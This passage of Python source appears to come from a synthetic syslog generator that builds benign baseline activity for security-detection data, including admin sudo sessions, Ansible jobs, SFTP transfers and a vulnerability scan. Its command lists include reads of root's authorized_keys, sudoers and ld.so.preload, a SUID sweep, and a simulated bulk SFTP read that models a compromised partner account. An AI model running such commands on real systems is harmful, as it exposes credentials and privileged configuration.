    "web": ["/usr/bin/systemctl status apache2", "/usr/sbin/apachectl configtest",
            "/usr/bin/systemctl reload apache2", "/usr/bin/tail -n 200 /var/log/apache2/error.log",
            "/usr/bin/certbot certificates", "/usr/bin/chown -R www-data:www-data /var/www/html/uploads"],
    "app": ["/usr/bin/systemctl restart orders-api.service", "/usr/bin/journalctl -u orders-api -n 100 --no-pager",
            "/usr/bin/docker ps", "/usr/bin/docker logs --tail 100 orders-api",
            "/usr/bin/systemctl status inventory-worker.service",
            "/usr/bin/chown -R deploy:deploy /opt/orders-api", "/usr/bin/chmod 640 /etc/orders-api/config.yaml"],
    "db": ["/usr/bin/systemctl status postgresql-16", "/usr/bin/du -sh /var/lib/pgsql/16/data",
           "/usr/bin/tail -n 100 /var/lib/pgsql/16/data/log/postgresql-Thu.log"],
    "ci": ["/usr/bin/systemctl status jenkins", "/usr/bin/journalctl -u jenkins -n 200 --no-pager",
           "/usr/bin/df -h /var/lib/jenkins", "/usr/bin/systemctl restart jenkins",
           "/usr/bin/chown -R jenkins:jenkins /var/lib/jenkins/workspace"],
    "scm": ["/usr/bin/systemctl status bitbucket", "/usr/bin/df -h /var/atlassian",
            "/usr/bin/tail -n 200 /var/atlassian/application-data/bitbucket/log/atlassian-bitbucket.log"],
    "monitoring": ["/usr/bin/systemctl restart grafana-server", "/usr/bin/systemctl status prometheus",
                   "/usr/bin/journalctl -u grafana-server -n 100 --no-pager"],
    "automation": ["/usr/bin/systemctl status awx-task", "/usr/bin/du -sh /var/lib/awx/projects"],
    "log": ["/usr/bin/systemctl status rsyslog", "/usr/bin/du -sh /var/log/remote",
            "/usr/bin/systemctl restart rsyslog", "/usr/bin/journalctl --disk-usage",
            "/usr/bin/journalctl --vacuum-size=2G"],
    "sftp": ["/usr/bin/du -sh /srv/sftp", "/usr/bin/ls -la /srv/sftp/inbound",
             "/usr/bin/chmod 750 /srv/sftp/inbound"],
}
_COMMON_COMMANDS = {
    "ubuntu": ["/usr/bin/apt update", "/usr/bin/apt list --upgradable", "/usr/bin/df -h",
               "/usr/bin/systemctl list-units --failed", "/usr/bin/ss -tlnp"],
    "rhel": ["/usr/bin/dnf check-update", "/usr/bin/df -h", "/usr/bin/systemctl list-units --failed",
             "/usr/bin/ss -tlnp", "/usr/sbin/sestatus", "/usr/bin/firewall-cmd --list-all"],
}
_ROLE_CRON = {
    "web": ["/usr/bin/certbot -q renew"],
    "app": ["/opt/orders/bin/purge-tmp.sh"],
    "db": ["/usr/local/bin/pg_backup.sh nightly"],
    "ci": ["/usr/bin/find /var/lib/jenkins/workspace -maxdepth 1 -mtime +14 -exec rm -rf {} +"],
    "scm": ["/opt/atlassian/bitbucket/bin/gc-repos.sh"],
    "monitoring": ["/usr/local/bin/prom_snapshot.sh"],
    "log": ["/usr/sbin/logrotate /etc/logrotate.d/remote"],
    "sftp": ["/usr/local/bin/sftp_sweep.sh /srv/sftp/inbound"],
}
_DISTRO_CRON = {
    "ubuntu": ["   cd / && run-parts --report /etc/cron.hourly",
               "command -v debian-sa1 > /dev/null && debian-sa1 1 1"],
    "rhel": ["run-parts /etc/cron.hourly", "/usr/lib64/sa/sa1 1 1"],
}


def _distro(host):
    return "rhel" if _rhel(host) else "ubuntu"


def _b_admin_session(config, ctx):
    """A person signs in, runs a few sudo commands for their kind of server, signs out."""
    user, src = _person(config, ctx)
    hosts = _user_hosts(config, ctx, user) or _hosts(config)
    host = random.choice(hosts)
    if (_dept(config, ctx, user) in ("IT", "DevOps") and host.get("role") != "automation"
            and not focus_source_ip() and random.random() < 0.04):
        src = _automation_host(config)      # working from the Ansible server's shell
    seq = _Seq(host)
    pid, port, method = _pid(), _port(), _auth_method(user)
    if method == "keyboard-interactive/pam" and random.random() < 0.08:
        # a mistyped password first, then the real one
        _pam_auth(seq, f"sshd[{pid}]", "sshd", "ssh", user, False, rhost=src)
        seq.add(_sshd_fac(host), _INFO, f"sshd[{pid}]",
                f"Failed keyboard-interactive/pam for {user} from {src} port {port} ssh2")
        seq.gap(3, 9)
    sid = _ssh_open(seq, user, src, method, pid, port, key=_key(user))
    tty = random.randint(0, 3)
    pool = _ROLE_COMMANDS.get(host.get("role"), []) + _COMMON_COMMANDS[_distro(host)]
    for cmd in random.sample(pool, k=min(len(pool), random.randint(0, 3))):
        seq.gap(8, 120)
        _sudo(seq, user, cmd, tty=tty)
        seq.gap(0.2, 4)
        _sudo_end(seq)
    if _dept(config, ctx, user) in ("IT", "DevOps"):
        _admin_extra(seq, config, ctx, user, tty)
    if host.get("role") == "db" and random.random() < 0.15:
        seq.gap(10, 60)
        seq.add(_AUTH, _NOTICE, "su", f"(to postgres) {user} on pts/{tty}")
        seq.add(_AUTHPRIV, _INFO, "su",
                f"pam_unix(su-l:session): session opened for user postgres(uid=26) by {user}(uid={_uid(user)})")
        seq.gap(30, 300)
        seq.add(_AUTHPRIV, _INFO, "su", "pam_unix(su-l:session): session closed for user postgres")
    seq.gap(20, 900)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _admin_extra(seq, config, ctx, user, tty):
    """The everyday look-alikes of the inside threats, from the people who do them for a
    living: a root shell, a short capture on the web port, a netfilter module."""
    host = seq.host
    roll = random.random()
    if roll < 0.06:                    # sudo -i: sudo logs the target shell
        seq.gap(8, 90)
        _sudo(seq, user, "/bin/bash", tty=tty)
        seq.gap(30, 900)
        _sudo_end(seq)
    elif roll < 0.10:                  # sudo su -: su runs as root, so pam_unix says uid=0
        seq.gap(8, 90)
        _sudo(seq, user, "/usr/bin/su -", tty=tty)
        spid = _pid()
        seq.add(_AUTH, _NOTICE, f"su[{spid}]", f"(to root) {user} on pts/{tty}")
        seq.add(_AUTHPRIV, _INFO, f"su[{spid}]",
                f"pam_unix(su-l:session): session opened for user root(uid=0) by {user}(uid=0)")
        seq.gap(30, 900)
        seq.add(_AUTHPRIV, _INFO, f"su[{spid}]", "pam_unix(su-l:session): session closed for user root")
        _sudo_end(seq)
    elif roll < 0.13 and host.get("role") in ("web", "app") and _dept(config, ctx, user) == "IT":
        seq.gap(8, 90)
        _sudo(seq, user, f"/usr/bin/tcpdump -i {_iface(host)} -nn -c 500 port 443", tty=tty)
        seq.gap(0.05, 0.3)
        _kernel(seq, _INFO, _promisc_line(host, True))
        seq.gap(2, 25)
        _kernel(seq, _INFO, _promisc_line(host, False))
        _sudo_end(seq)
    elif roll < 0.16 and host.get("role") in ("app", "ci"):
        seq.gap(8, 90)
        _sudo(seq, user, "/usr/sbin/modprobe " + random.choice(("br_netfilter", "nf_conntrack")), tty=tty)
        seq.gap(0.1, 1)
        _sudo_end(seq)
    elif roll < 0.165:
        # Habit: try `su -`, which fails (root is locked on Ubuntu, and nobody carries the
        # RHEL root password), then fall back to sudo -i. Twin of su_brute.
        tag = f"su[{_pid()}]"
        seq.gap(8, 90)
        _su_fail(seq, user, tty, tag=tag)
        seq.gap(2, 10)
        _sudo(seq, user, "/bin/bash", tty=tty)
        seq.gap(30, 600)
        _sudo_end(seq)
    elif roll < 0.175 and host.get("role") in ("app", "ci"):
        # The deploy service account allowed to run containers. usermod touches a local
        # account only; once per host.
        done = _USERMOD_DONE.setdefault(host["hostname"], set())
        if "deploy" not in done:
            done.add("deploy")
            seq.gap(8, 90)
            _sudo(seq, user, "/usr/sbin/usermod -aG docker deploy", tty=tty)
            mpid = _pid()
            seq.add(_AUTH, _INFO, f"usermod[{mpid}]", "add 'deploy' to group 'docker'")
            seq.add(_AUTH, _INFO, f"usermod[{mpid}]", "add 'deploy' to shadow group 'docker'")
            _sudo_end(seq)
    elif roll < 0.18 and _dept(config, ctx, user) == "IT":
        # A new admin added to the local admin group by IT (twin of sudo_group_add).
        mates = [u for u in _linux_people(config, ctx)
                 if u != user and _dept(config, ctx, u) in ("IT", "DevOps")]
        if mates:
            group = "wheel" if _rhel(host) else "sudo"
            mate = random.choice(mates)
            seq.gap(8, 90)
            _sudo(seq, user, f"/usr/bin/gpasswd -a {mate} {group}", tty=tty)
            _gpasswd_add(seq, mate, group)
            _sudo_end(seq)
    elif roll < 0.20 and host.get("role") == "app":
        # A throwaway debugging container (twin of privileged_container).
        image = random.choice(("alpine", "busybox", "curlimages/curl"))
        port_no = len(_CONTAINERS["app"]) + 1
        cid = hashlib.sha256(f"dbg:{random.random()}".encode()).hexdigest()
        seq.gap(8, 90)
        _sudo(seq, user, f"/usr/bin/docker run --rm -it {image} sh", tty=tty)
        seq.gap(0.5, 2)
        veth = _container_up(seq, port_no)
        seq.gap(20, 300)
        _container_down(seq, cid, veth, port_no)
        _sudo_end(seq)
    elif roll < 0.24 and _domain_user(user) and user not in seq.sudo_cached:
        # A mistyped sudo password (twin of sudo_brute). pam_sss logs the miss; sudo's
        # own "N incorrect password attempt(s)" line is written only when it gives up or the
        # person aborts at the prompt, which a few do here after one miss.
        cmd = random.choice(_ROLE_COMMANDS.get(host.get("role"), []) + _COMMON_COMMANDS[_distro(host)])
        seq.gap(8, 90)
        _pam_auth(seq, "sudo", "sudo", f"/dev/pts/{tty}", user, False, logname=user, uid=_uid(user),
                  ruser=user)
        seq.gap(2, 6)
        if random.random() < 0.2:
            seq.add(_AUTHPRIV, _ALERT, "sudo",
                    f"   {user} : 1 incorrect password attempt ; TTY=pts/{tty} ; PWD={_home(user)} ; "
                    f"USER=root ; COMMAND={cmd}")
        else:
            _sudo(seq, user, cmd, tty=tty)
            seq.gap(0.2, 4)
            _sudo_end(seq)
    elif roll < 0.27:
        # Reading the files an intruder would write (read-only twin of ld_preload,
        # pam_backdoor, authorized_keys, sudoers_nopasswd, wtmp_tamper): the
        # path is on the sudo line, but no write verb or redirect precedes it.
        seq.gap(8, 90)
        _sudo(seq, user, random.choice(_CONFIG_READS), tty=tty)
        seq.gap(0.2, 3)
        _sudo_end(seq)


# Read-only looks at the files the persistence/evasion threats write.
_CONFIG_READS = ("/usr/bin/cat /etc/ld.so.preload", "/usr/bin/grep -n pam_duo /etc/pam.d/sshd",
                 "/usr/bin/cat /root/.ssh/authorized_keys", "/usr/bin/ls -l /etc/sudoers.d",
                 "/usr/bin/last -f /var/log/btmp -n 50", "/usr/bin/utmpdump /var/log/wtmp",
                 "/usr/bin/lastb -n 50")


_USERMOD_DONE = {}


def _su_fac(host):
    # util-linux su calls openlog(..., LOG_AUTH) on every distro, so its own "(to X)" and
    # "FAILED SU" lines are facility auth -- unlike sshd, whose facility differs by distro.
    return _AUTH


def _su_fail(seq, user, tty, target="root", tag=None):
    """A wrong password at `su`: pam_unix refuses the local target account, then su's own
    FAILED SU line (util-linux). rhost is empty for a local su."""
    tag = tag or f"su[{_pid()}]"
    _pam_auth(seq, tag, "su-l", f"pts/{tty}", target, False, logname=user, uid=_uid(user), ruser=user)
    seq.add(_su_fac(seq.host), _NOTICE, tag, f"FAILED SU (to {target}) {user} on pts/{tty}")
    return tag


def _su_ok(seq, user, tty, target="root", tag=None):
    """`su -` with the target's own password (no sudo line): pam_unix names the person's
    real UID as the opener, which `sudo su -` never does (it shows uid=0)."""
    tag = tag or f"su[{_pid()}]"
    seq.add(_su_fac(seq.host), _NOTICE, tag, f"(to {target}) {user} on pts/{tty}")
    seq.add(_AUTHPRIV, _INFO, tag,
            f"pam_unix(su-l:session): session opened for user {target}(uid={_uid(target)}) "
            f"by {user}(uid={_uid(user)})")
    return tag


_ANSIBLE_MODULES = ("setup", "apt", "dnf", "copy", "template", "systemd", "file", "lineinfile", "stat",
                    "authorized_key")

# System accounts an Ansible role creates for the agent or service it installs.
_SERVICE_ACCOUNTS = ("node_exporter", "promtail", "prometheus", "grafana-agent", "svc_orders",
                     "filebeat", "telegraf")
_SERVICE_CREATED = {}


def _ansible_user_task(seq):
    """The user module with system: yes: useradd -r takes the next free UID below 1000.
    Each name is created once per host."""
    h = seq.host
    made = _SERVICE_CREATED.setdefault(h["hostname"], {})
    free = [n for n in _SERVICE_ACCOUNTS if n not in made]
    if not free:
        return False
    name = random.choice(free)
    sid = _stable("sysuid:" + h["hostname"], 985, 994) - len(made)
    made[name] = sid
    upid = _pid()
    shell = "/sbin/nologin" if _rhel(h) else "/usr/sbin/nologin"
    seq.add(_AUTH, _INFO, f"useradd[{upid}]", f"new group: name={name}, GID={sid}")
    seq.add(_AUTH, _INFO, f"useradd[{upid}]",
            f"new user: name={name}, UID={sid}, GID={sid}, home=/home/{name}, shell={shell}, from=none")
    return True


def _automation_host(config):
    h = _hosts_by_role(config, "automation")
    return h[0]["ip"] if h else mgmt_plane.admin_source(config)


def _b_ansible(config, ctx):
    """An Ansible / AWX job: key login from the automation server, sudo BECOME per task."""
    host = random.choice([h for h in _hosts(config) if h.get("role") != "automation"] or _hosts(config))
    src = _automation_host(config)
    seq = _Seq(host)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, "ansible", src, "publickey", pid, port, key=_key("ansible"))
    tmp_pid = random.randint(10000, 99999)
    reloaded = False
    mods = [m for m in _ANSIBLE_MODULES if not (m == "apt" and _rhel(host)) and not (m == "dnf" and not _rhel(host))]
    mods.append("firewalld" if _rhel(host) else ("ufw" if host.get("firewall") == "ufw" else "stat"))
    tasks = ["setup"] + random.sample(mods, k=random.randint(1, 5))
    if random.random() < 0.04:
        tasks.append("user")
    if random.random() < 0.03:
        tasks.append("service_deploy")
    if random.random() < 0.03:
        tasks.append("rsyslog_restart")
    for mod in tasks:
        seq.gap(1.5, 12)
        become = "".join(random.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(32))
        rnd = random.randint(10**14, 10**15 - 1)
        # The temp dir is named from the controller's clock a moment before the sudo line.
        ansiball = {"service_deploy": "systemd", "rsyslog_restart": "systemd"}.get(mod, mod)
        _sudo(seq, "ansible",
              lambda dt, b=become, m=ansiball, r=rnd: (
                  f"/bin/sh -c echo BECOME-SUCCESS-{b} ; /usr/bin/python3 /home/ansible/.ansible/"
                  f"tmp/ansible-tmp-{dt.timestamp() - 0.4:.4f}-{tmp_pid}-{r}/AnsiballZ_{m}.py"))
        seq.gap(0.5, 6)
        if mod == "user":
            _ansible_user_task(seq)
        elif mod == "service_deploy":
            _ansible_service_deploy(seq, sid)
        elif mod == "rsyslog_restart":
            _ansible_rsyslog_restart(seq)
        if mod in ("template", "lineinfile") and not reloaded and random.random() < 0.15:
            _sshd_reload(seq)          # the task changed sshd_config; its handler reloads sshd
            reloaded = True
        _sudo_end(seq)
    seq.gap(1, 4)
    _ssh_close(seq, "ansible", src, pid, port, sid)
    return seq.lines()


# Agents an Ansible role installs as a service: (unit, Description=)
_AGENT_UNITS = (("node_exporter.service", "Prometheus Node Exporter"),
                ("promtail.service", "Promtail service"),
                ("filebeat.service", "Filebeat sends log files to Logstash or directly to Elasticsearch."),
                ("telegraf.service", "Telegraf"))
_UNITS_DEPLOYED = {}


def _ansible_service_deploy(seq, sid):
    """The systemd module with daemon_reload and state=started after a role templated a
    new unit file: the twin of systemd_persistence. Each agent once per host."""
    h = seq.host
    done = _UNITS_DEPLOYED.setdefault(h["hostname"], set())
    free = [u for u in _AGENT_UNITS if u[0] not in done]
    if not free:
        return
    unit, desc = random.choice(free)
    done.add(unit)
    _systemctl_reload(seq, sid)
    seq.gap(0.2, 1.5)
    _systemd(seq, "Started " + _systemd_ident(h, unit, desc) + ".")
    if unit == "node_exporter.service":
        _node_exporter_start(seq)


def _slog_time(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%S.") + f"{dt.microsecond // 1000:03d}Z"


def _node_exporter_start(seq):
    """node_exporter 1.9's start-up lines (log/slog text handler) as journald hands them
    to rsyslog: facility daemon, ident node_exporter."""
    tag = f"node_exporter[{_pid()}]"
    lines = (
        ("node_exporter.go:216", 'msg="Starting node_exporter" version="(version=1.9.1, branch=HEAD, '
                                 'revision=f2ec547b49af53815038a50265aa2adcd1275959)"'),
        ("node_exporter.go:217", 'msg="Build context" build_context="(go=go1.23.7, platform=linux/amd64, '
                                 'user=root@7e5b1f9e7ad6, date=20250401-15:19:01, tags=unknown)"'),
        ("tls_config.go:347", 'msg="Listening on" address=[::]:9100'),
        ("tls_config.go:350", 'msg="TLS is disabled." http2=false address=[::]:9100'),
    )
    seq.gap(0.05, 0.3)
    for src, rest in lines:
        seq.add(_DAEMON, _INFO, tag, lambda dt, s_=src, r=rest: f"time={_slog_time(dt)} level=INFO source={s_} {r}")


def _ansible_rsyslog_restart(seq):
    """A handler restarting rsyslog after its config changed: the twin of rsyslog being
    stopped (audit_tamper), except it comes straight back."""
    h = seq.host
    ident = _systemd_ident(h, "rsyslog.service", "System Logging Service")
    _systemd(seq, f"Stopping {ident}...")
    _rsyslogd(seq, "exiting on signal 15.")
    seq.gap(0.1, 0.5)
    _systemd(seq, "rsyslog.service: Deactivated successfully.")
    _systemd(seq, f"Stopped {ident}.")
    _systemd(seq, f"Starting {ident}...")
    _rsyslogd(seq, "start", xpid=random.randint(1500, 90000))
    _systemd(seq, f"Started {ident}.")


def _sshd_reload(seq):
    """systemctl reload of sshd: the master process re-execs on SIGHUP and logs its
    listeners again."""
    h = seq.host
    unit, desc = ("sshd.service", "OpenSSH server daemon") if _rhel(h) else \
        ("ssh.service", "OpenBSD Secure Shell server")
    ident = _systemd_ident(h, unit, desc)
    mpid = _stable("sshd-master:" + h["hostname"], 700, 1500)
    _systemd(seq, f"Reloading {ident}...")
    seq.add(_sshd_fac(h), _INFO, f"sshd[{mpid}]", "Received SIGHUP; restarting.")
    seq.add(_sshd_fac(h), _INFO, f"sshd[{mpid}]", "Server listening on 0.0.0.0 port 22.")
    seq.add(_sshd_fac(h), _INFO, f"sshd[{mpid}]", "Server listening on :: port 22.")
    _systemd(seq, f"Reloaded {ident}.")


def _b_deploy(config, ctx):
    """A Jenkins deploy job: key login as deploy, restart the service, sign out."""
    targets = _hosts_by_role(config, "app", "web") or _hosts(config)
    host = random.choice(targets)
    ci = _hosts_by_role(config, "ci")
    src = ci[0]["ip"] if ci else mgmt_plane.admin_source(config)
    seq = _Seq(host)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, "deploy", src, "publickey", pid, port, key=_key("deploy"))
    svc = "apache2" if host.get("role") == "web" else random.choice(("orders-api", "inventory-worker"))
    seq.gap(5, 40)
    _sudo(seq, "deploy", f"/usr/bin/systemctl restart {svc}.service", pwd="/opt/deploy")
    seq.gap(1, 8)
    _sudo_end(seq)
    seq.gap(1, 5)
    _ssh_close(seq, "deploy", src, pid, port, sid)
    return seq.lines()


def _b_backup(config, ctx):
    """The backup server pulls a database dump over SSH."""
    targets = _hosts_by_role(config, "db") or _hosts(config)
    host = random.choice(targets)
    src = (config.get("server_roles") or {}).get("backup01") or "10.1.5.20"
    seq = _Seq(host)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, "svc_backup", src, "publickey", pid, port, key=_key("svc_backup"))
    seq.gap(2, 10)
    _sudo(seq, "svc_backup", "/usr/bin/pg_dumpall --clean", run_as="postgres", pwd="/var/backups")
    seq.gap(60, 600)
    _sudo_end(seq, run_as="postgres")
    seq.gap(1, 5)
    _ssh_close(seq, "svc_backup", src, pid, port, sid)
    return seq.lines()


_ANACRON_DONE = {}


def _anacron(seq):
    """RHEL's /etc/cron.hourly/0anacron: until cron.daily has run today it starts anacron,
    which waits for START_HOURS_RANGE (3-22) and then runs the daily job after its delay
    (5 min + RANDOM_DELAY up to 45). Once it has run, 0anacron exits silently."""
    h = seq.host
    now = datetime.now(timezone.utc)
    if _ANACRON_DONE.get(h["hostname"]) == now.date():
        return
    tag = f"anacron[{_pid()}]"
    seq.gap(0.05, 0.5)
    seq.add(_CRON, _NOTICE, tag, f"Anacron started on {now:%Y-%m-%d}")
    if now.hour < 3:
        seq.add(_CRON, _NOTICE, tag, "Normal exit (0 jobs run)")
        return
    _ANACRON_DONE[h["hostname"]] = now.date()
    delay = 5 + random.randint(0, 45)
    seq.add(_CRON, _NOTICE, tag, f"Will run job `cron.daily' in {delay} min.")
    seq.add(_CRON, _NOTICE, tag, "Jobs will be executed sequentially")
    seq.gap(delay * 60)
    seq.add(_CRON, _NOTICE, tag, "Job `cron.daily' started")
    seq.gap(5, 120)
    seq.add(_CRON, _NOTICE, tag, "Job `cron.daily' terminated")
    seq.add(_CRON, _NOTICE, tag, "Normal exit (1 job run)")


def _b_cron(config, ctx):
    host = random.choice(_hosts(config))
    seq = _Seq(host)
    jobs = _DISTRO_CRON[_distro(host)] + _ROLE_CRON.get(host.get("role"), [])
    job = random.choice(jobs)
    _cron_run(seq, job)
    if _rhel(host) and job == "run-parts /etc/cron.hourly":
        _anacron(seq)
    return seq.lines()


def _partners(config):
    return _conf(config).get("sftp_partners") or ["acme_edi", "globex_ftp", "initech_xfer"]


# Partners are chrooted (ChrootDirectory /srv/sftp/%u, ForceCommand internal-sftp -f
# AUTHPRIV -l INFO), so paths are chroot-relative. Formats are sftp-server.c's logit()
# lines (OpenSSH 9.x): session opened/closed, opendir/closedir, open with portable flags,
# close with byte counts, set modtime (sftp -p), remove name.
_SFTP_DOCS = {"acme_edi": ("PO", "edi"), "globex_ftp": ("GLX_ORDERS", "csv"),
              "initech_xfer": ("TPS_REPORT", "xml")}


def _sftp_name(partner, kind, dt=None):
    prefix, ext = _SFTP_DOCS.get(partner, ("FILE", "dat"))
    if kind == "out":
        prefix = {"edi": "INV", "csv": "GLX_ACK", "xml": "TPS_ACK"}.get(ext, "OUT")
    stamp = (dt or datetime.now(timezone.utc)) - timedelta(minutes=random.randint(0, 600))
    return f"{prefix}_{stamp:%Y%m%d_%H%M%S}_{random.randint(1000, 9999)}.{ext}"


def _sftp_session(seq, partner, src, sshd_pid, bulk=False):
    """The file activity inside one partner SFTP session. bulk: someone walking every
    directory and reading everything there (what follows a partner account falling)."""
    tag = f"internal-sftp[{sshd_pid + 1}]"
    log = lambda msg: seq.add(_AUTHPRIV, _INFO, tag, msg)
    log(f"session opened for local user {partner} from [{src}]")
    seq.gap(0.2, 1.5)
    if bulk:
        for d in ("/", "/inbound", "/outbound", "/archive"):
            log(f'opendir "{d}"')
            log(f'closedir "{d}"')
            seq.gap(0.3, 2)
        for d in ("/archive", "/outbound", "/inbound"):
            for _ in range(random.randint(8, 25)):
                f = f"{d}/{_sftp_name(partner, 'out' if d == '/outbound' else 'in')}"
                log(f'open "{f}" flags READ mode 0666')
                seq.gap(0.05, 1.5)
                log(f'close "{f}" bytes read {random.randint(2000, 900000)} written 0')
    else:
        if random.random() < 0.6:                      # drop new documents in inbound
            log('opendir "/inbound"')
            log('closedir "/inbound"')
            for _ in range(random.randint(1, 4)):
                f = f"/inbound/{_sftp_name(partner, 'in')}"
                log(f'open "{f}" flags WRITE,CREATE,TRUNCATE mode 0644')
                seq.gap(0.1, 6)
                log(f'close "{f}" bytes read 0 written {random.randint(800, 400000)}')
                if random.random() < 0.3:
                    log(lambda dt, f=f: f'set "{f}" modtime {dt - timedelta(minutes=random.randint(1, 90)):%Y%m%d-%H:%M:%S}')
        if random.random() < 0.6:                      # collect replies, then clear them
            log('opendir "/outbound"')
            log('closedir "/outbound"')
            for _ in range(random.randint(1, 3)):
                f = f"/outbound/{_sftp_name(partner, 'out')}"
                log(f'open "{f}" flags READ mode 0666')
                seq.gap(0.1, 4)
                log(f'close "{f}" bytes read {random.randint(500, 60000)} written 0')
                log(f'remove name "{f}"')
    seq.gap(0.2, 2)
    log(f"session closed for local user {partner} from [{src}]")


def _b_partner_sftp(config, ctx):
    """A partner drops or collects files on the SFTP server from their own fixed address."""
    host = random.choice(_hosts_by_role(config, "sftp") or _exposed_hosts(config))
    partner = random.choice(_partners(config))
    src = rare_external_ip("linux-sftp-partner:" + partner)
    seq = _Seq(host)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, partner, src, "password", pid, port)
    seq.add(_sshd_fac(host), _INFO, f"sshd[{pid}]", f"subsystem request for sftp by user {partner}")
    _sftp_session(seq, partner, src, pid)
    _ssh_close(seq, partner, src, pid, port, sid)
    return seq.lines()


def _b_internet_noise(config, ctx):
    """What any internet-facing sshd sees all day: scanners that connect and leave."""
    host = random.choice(_exposed_hosts(config))
    src = random_external_ip(config)
    seq = _Seq(host)
    pid, port, fac = _pid(), _port(), _sshd_fac(host)
    roll = random.random()
    if roll < 0.4:
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Connection closed by {src} port {port} [preauth]")
    elif roll < 0.65:
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Received disconnect from {src} port {port}:11: Bye Bye [preauth]")
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Disconnected from {src} port {port} [preauth]")
    elif roll < 0.8:
        if _rhel(host):
            # OpenSSH 8.7 (RHEL 9) logs this at error; 9.6 (Ubuntu 24.04) only at verbose.
            seq.add(fac, _ERR, f"sshd[{pid}]",
                    f"error: kex_exchange_identification: Connection closed by remote host")
            seq.add(fac, _INFO, f"sshd[{pid}]", f"Connection closed by {src} port {port}")
        else:
            seq.add(fac, _INFO, f"sshd[{pid}]", f"Connection closed by {src} port {port} [preauth]")
    else:
        user = random.choice(("admin", "test", "user", "ubuntu", "oracle"))
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Invalid user {user} from {src} port {port}")
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Connection closed by invalid user {user} {src} port {port} [preauth]")
    return seq.lines()


# Timer-driven units: (unit, description, lines the unit itself logs)
_TIMER_UNITS = {
    "ubuntu": [("apt-daily.service", "Daily apt download activities", []),
               ("apt-daily-upgrade.service", "Daily apt upgrade and clean activities", []),
               ("logrotate.service", "Rotate log files", []),
               ("man-db.service", "Daily man-db regeneration", []),
               ("sysstat-collect.service", "system activity accounting tool", []),
               ("systemd-tmpfiles-clean.service", "Cleanup of Temporary Directories", []),
               ("motd-news.service", "Message of the Day", [])],
    "rhel": [("dnf-makecache.service", "dnf makecache",
              [("dnf", "Metadata cache refreshed recently.")]),
             ("logrotate.service", "Rotate log files", []),
             ("sysstat-collect.service", "system activity accounting tool", []),
             ("systemd-tmpfiles-clean.service", "Cleanup of Temporary Directories", [])],
}


def _b_systemd_timer(config, ctx):
    """A timer fires a oneshot unit: Starting, its own output, Deactivated, Finished."""
    host = random.choice(_hosts(config))
    unit, desc, output = random.choice(_TIMER_UNITS[_distro(host)])
    ident = _systemd_ident(host, unit, desc)
    seq = _Seq(host)
    _systemd(seq, f"Starting {ident}...")
    for tag, msg in output:
        seq.gap(0.5, 8)
        seq.add(_DAEMON, _INFO, f"{tag}[{_pid()}]", msg)
    if unit == "logrotate.service":
        seq.gap(0.5, 10)
        _rsyslogd(seq, "rsyslogd was HUPed")    # the rsyslog postrotate script's SIGHUP
    seq.gap(0.05, 20)
    _systemd(seq, f"{unit}: Deactivated successfully.")
    _systemd(seq, f"Finished {ident}.")
    return seq.lines()


def _b_ufw_noise(config, ctx):
    """The commonest [UFW BLOCK] line on a server LAN: the gateway's IGMP membership
    query, which ufw's default policy drops (mDNS and SSDP it allows)."""
    hosts = [h for h in _hosts(config) if h.get("firewall") == "ufw"]
    if not hosts:
        return _b_cron(config, ctx)
    host = random.choice(hosts)
    seq = _Seq(host)
    _kernel(seq, _WARNING, _ufw_line(host, "UFW BLOCK", _gateway(host), "224.0.0.1",
                                     "LEN=36 TOS=0x00 PREC=0xC0 TTL={ttl} ID=0 DF PROTO=2", ttl=1,
                                     dst_mac="01:00:5e:00:00:01"))
    return seq.lines()


def _ntp_sources(config):
    """The site DCs the servers sync time from: (ip, fqdn)."""
    domain = _conf(config).get("ad_domain", f"corp.{ORG}.local")
    dcs = [(h["ip"], f"{n.lower()}.{domain}")
           for n, h in sorted((config.get("domain_controller_hosts") or {}).items())
           if isinstance(h, dict) and h.get("site") == "Columbus" and h.get("ip")]
    return dcs or [("10.0.10.10", f"dc01.{domain}")]


def _b_chrony(config, ctx):
    """chronyd switches to another DC as its time source."""
    host = random.choice(_hosts(config))
    ip, fqdn = random.choice(_ntp_sources(config))
    seq = _Seq(host)
    seq.add(_DAEMON, _INFO, f"chronyd[{_stable('chronyd:' + host['hostname'], 600, 1400)}]",
            f"Selected source {ip} ({fqdn})")
    return seq.lines()


# ── Scheduled work: the weekly scan and the monthly patch reboot ────────────────────

def _scan_window():
    """The credentialed vulnerability scan runs Saturday 01:00-04:00 Eastern."""
    t = eastern_now()
    return t.weekday() == 5 and 1 <= t.hour < 4


def _scanner_ip(config):
    return _conf(config).get("scanner_ip") or "10.0.30.50"


_SCAN_COMMANDS = {
    "ubuntu": ["/usr/bin/dpkg-query -W -f ${Package} ${Version}\\n", "/usr/bin/cat /etc/os-release",
               "/usr/bin/ss -tulpn", "/usr/bin/cat /etc/ssh/sshd_config", "/usr/bin/uname -a",
               "/usr/bin/find / -xdev -perm -4000 -type f", "/usr/sbin/sysctl -a",
               "/usr/bin/cat /etc/sudoers"],
    "rhel": ["/usr/bin/rpm -qa --qf %{NAME}-%{VERSION}-%{RELEASE}\\n", "/usr/bin/cat /etc/redhat-release",
             "/usr/bin/ss -tulpn", "/usr/bin/cat /etc/ssh/sshd_config", "/usr/bin/uname -a",
             "/usr/bin/find / -xdev -perm -4000 -type f", "/usr/sbin/sysctl -a",
             "/usr/bin/cat /etc/sudoers"],
}


def _b_vuln_scan(config, ctx):
    """The weekly credentialed scan from the scanner: unauthenticated probes for weak
    key exchange first, then svc_nessus signs in with its key and runs read-only commands
    through sudo, including the SUID sweep and a sudoers read an intruder would also do."""
    host = random.choice([h for h in _hosts(config) if not h.get("exposed")] or _hosts(config))
    src = _scanner_ip(config)
    seq = _Seq(host)
    fac = _sshd_fac(host)
    for _ in range(random.randint(1, 3)):
        pid, port = _pid(), _port()
        if random.random() < 0.5:
            seq.add(fac, _INFO, f"sshd[{pid}]",
                    f"Unable to negotiate with {src} port {port}: no matching key exchange method found. "
